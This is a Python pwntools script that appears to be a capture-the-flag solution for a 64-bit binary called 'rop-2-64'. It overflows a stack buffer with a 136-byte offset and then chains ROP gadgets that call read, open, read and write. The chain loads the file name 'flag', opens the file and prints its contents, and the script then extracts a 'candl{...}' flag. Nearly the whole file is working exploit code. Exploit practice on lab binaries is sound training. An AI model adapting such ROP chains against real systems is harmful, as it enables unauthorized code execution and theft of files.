from pwn import *
import re

elf = ELF('./rop-2-64')

io = elf.process()

# function addresses
read_addr = elf.symbols['read']
open_addr = elf.symbols['open']
write_addr = elf.symbols['write']

# writable buffer
buf = 0x601050

# gadgets
pop_rdi = 0x400743
pop_rsi_r15 = 0x400741
pop_rdx = 0x400668

# same payload as 32 bit version but register first for 64 bit

payload = b"A" * 136 # offset

# read(0, buf, 4)
payload += p64(pop_rdi)
payload += p64(0) # file descripter 0 for stdin
payload += p64(pop_rsi_r15)
payload += p64(buf)
payload += p64(0) # dummy for r15
payload += p64(pop_rdx)
payload += p64(4) # read 4 bytes
payload += p64(read_addr)

# open(buf, 0)
payload += p64(pop_rdi)
payload += p64(buf)
payload += p64(pop_rsi_r15)
payload += p64(0) + p64(0) # rsi = O_RDONLY (0), r15 = dummy
payload += p64(open_addr)

# read(3, buf, 0x100)
payload += p64(pop_rdi)
payload += p64(3) # file descriptor 3 because 0, 1, and 2 are used
payload += p64(pop_rsi_r15)
payload += p64(buf)
payload += p64(0) # dummy for r15
payload += p64(pop_rdx)
payload += p64(0x100) # read 256 bytes
payload += p64(read_addr)

# write(1, buf, 0x100)
payload += p64(pop_rdi)
payload += p64(1) # file descriptor 1 for stdout
payload += p64(pop_rsi_r15)
payload += p64(buf)
payload += p64(0) # dummy for r15
payload += p64(pop_rdx)
payload += p64(0x100) # write 256 bytes
payload += p64(write_addr)

io.sendline(payload)
sleep(0.5)
io.send(b"flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
